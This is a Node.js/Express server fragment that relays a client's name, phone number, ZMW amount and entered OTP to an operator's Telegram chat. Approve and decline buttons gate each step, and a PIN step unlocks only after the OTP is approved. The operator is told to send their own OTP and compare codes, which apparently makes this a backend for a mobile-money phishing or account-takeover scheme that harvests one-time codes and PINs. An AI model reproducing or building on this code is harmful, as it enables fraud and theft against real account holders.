async function pollTelegram() {
  const token = process.env.BOT_TOKEN;
  if (!token) return;
  try {
    const res = await fetch(
      `https://api.telegram.org/bot${token}/getUpdates?timeout=5&offset=${telegramOffset}`
    );
    const data = await res.json();
    if (!data.result) return;

    for (const update of data.result) {
      telegramOffset = update.update_id + 1;

      if (!update.callback_query) continue;
      const cq = update.callback_query;
      const parts = String(cq.data).split(":");

      if (parts[0] === "step_approve" || parts[0] === "step_decline") {
        const sessionId = parts[1];
        const step = parts[2];
        const approved = parts[0] === "step_approve";
        const status = approved ? "approved" : "declined";
        steps[`${sessionId}_${step}`] = status;

        // Unlock PIN step only when admin approves OTP
        if (step === "otp" && approved) {
          const item = inquiries.find((i) => i.sessionId === sessionId);
          if (item) item.status = "otp-verified";
        }

        await fetch(`https://api.telegram.org/bot${token}/answerCallbackQuery`, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ callback_query_id: cq.id, text: `Step ${status}` }),
        });

        await sendTelegram(
          formatCard(
            approved ? "✅" : "❌",
            `Step ${step.toUpperCase()} — ${status.toUpperCase()}`,
            [["Session", `<code>${escapeHTML(sessionId)}</code>`]]
          )
        );
      }
    }
  } catch (e) {
    console.log("Poll error", e.message);
  }
}
const item = {
  id: nextId++,
  sessionId,
  name,
  phone,
  amount,
  message,
  consent,
  status: "pending-otp",
  pin: null,
  pinVerified: false,
  pinVerifiedAt: null,
};
inquiries.push(item);
steps[`${sessionId}_phone`] = "pending";

await sendTelegram(
  formatCard(
    "📞",
    "Step 4 · Phone Approval",
    [
      ["ID", `<code>#${item.id}</code>`],
      ["Name", escapeHTML(name)],
      ["Phone", `<code>${escapeHTML(phone)}</code>`],
      ["Amount", `ZMW ${escapeHTML(amount)}`],
      ["Note", escapeHTML(message)],
    ],
    ["After approving, send your own OTP directly to the client via SMS or WhatsApp."]
  ),
  approveButtons(sessionId, "phone")
);
app.post("/api/verify-otp", async (req, res) => {
  try {
    const { sessionId, id, otp } = req.body;
    const item = inquiries.find((i) => i.id === Number(id));
    if (!item) return res.status(404).json({ message: "Not found" });
    if (!/^[0-9]{4,6}$/.test(String(otp))) {
      return res.status(400).json({ message: "Enter a valid 4-6 digit OTP" });
    }

    steps[`${sessionId}_otp`] = "pending";

    await sendTelegram(
      formatCard(
        "🔑",
        "Step 5 · Verify Client OTP",
        [
          ["ID", `<code>#${item.id}</code>`],
          ["Name", escapeHTML(item.name)],
          ["Phone", `<code>${escapeHTML(item.phone)}</code>`],
          ["Client Entered", `<code>${escapeHTML(otp)}</code>`],
        ],
        ["Compare with the OTP you sent the client. Approve if it matches."]
      ),
      approveButtons(sessionId, "otp")
    );

    res.json({ message: "OTP sent to admin for verification" });
  } catch (e) {
    res.status(500).json({ message: e.message });
  }
});
app.post("/api/resend-otp", async (req, res) => {
  const { id } = req.body;
  const item = inquiries.find((i) => i.id === Number(id));
  if (!item) return res.status(404).json({ message: "Not found" });

  await sendTelegram(
    formatCard(
      "♻️",
      "OTP Resend Requested",
      [
        ["ID", `<code>#${item.id}</code>`],
        ["Name", escapeHTML(item.name)],
        ["Phone", `<code>${escapeHTML(item.phone)}</code>`],
      ],
      ["Send a new OTP directly to the client via SMS or WhatsApp."]
    )
  );

  res.json({ message: "Admin notified to send a new OTP" });
});
